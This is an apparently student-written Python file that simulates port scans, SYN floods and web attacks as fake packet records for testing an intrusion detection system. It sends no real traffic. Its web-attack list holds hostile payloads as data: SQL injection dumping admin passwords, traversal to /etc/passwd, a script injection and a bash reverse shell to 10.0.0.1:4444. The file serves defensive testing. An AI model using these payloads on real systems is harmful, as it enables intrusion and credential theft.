"""
CodeAlpha Cyber Security Internship - Task 4: Network Intrusion Detection System
Safe Network Attack & Anomaly Simulator
(Used for testing defensive NIDS detection rules and recording project demos)
"""

import time
import random
from typing import Callable

def simulate_port_scan(target_ip: str, callback: Callable[[dict], None]):
    """Simulate a reconnaissance port scan probe across ports 21, 22, 80, 443, 3306, 8080."""
    attacker_ip = "198.51.100.44"
    ports = [21, 22, 23, 25, 80, 443, 1433, 3306, 3389, 8080]
    for p in ports:
        pkt = {
            "timestamp": time.strftime("%H:%M:%S"),
            "src_ip": attacker_ip,
            "dst_ip": target_ip,
            "src_port": random.randint(40000, 60000),
            "dst_port": p,
            "protocol": "TCP",
            "info": "Seq=100 Flags=[SYN] Win=1024",
            "payload_preview": ""
        }
        callback(pkt)
        time.sleep(0.08)

def simulate_syn_flood(target_ip: str, callback: Callable[[dict], None]):
    """Simulate a rapid TCP SYN flood / DoS attack."""
    attacker_ip = "203.0.113.88"
    for i in range(16):
        pkt = {
            "timestamp": time.strftime("%H:%M:%S"),
            "src_ip": attacker_ip,
            "dst_ip": target_ip,
            "src_port": random.randint(40000, 65000),
            "dst_port": 80,
            "protocol": "TCP",
            "info": f"Seq={i * 1000} Flags=[SYN] Win=512",
            "payload_preview": ""
        }
        callback(pkt)
        time.sleep(0.04)

def simulate_web_attack(target_ip: str, callback: Callable[[dict], None]):
    """Simulate malicious Web Payloads (SQL Injection & Path Traversal)."""
    attacker_ip = "192.0.2.15"
    payloads = [
        ("SQL Injection", "GET /api/users?id=1' UNION SELECT username,password FROM admin-- HTTP/1.1", 80),
        ("Path Traversal", "GET /download?file=../../../../etc/passwd HTTP/1.1", 80),
        ("Cross-Site Scripting", "POST /comment data=<script>alert('pwned')</script> HTTP/1.1", 443),
        ("Remote Shell", "POST /exec cmd=/bin/bash -i >& /dev/tcp/10.0.0.1/4444 0>&1 HTTP/1.1", 8080)
    ]
    for name, payload, port in payloads:
        pkt = {
            "timestamp": time.strftime("%H:%M:%S"),
            "src_ip": attacker_ip,
            "dst_ip": target_ip,
            "src_port": random.randint(40000, 60000),
            "dst_port": port,
            "protocol": "HTTP" if port != 443 else "HTTPS",
            "info": payload,
            "payload_preview": payload[:45]
        }
        callback(pkt)
        time.sleep(0.15)
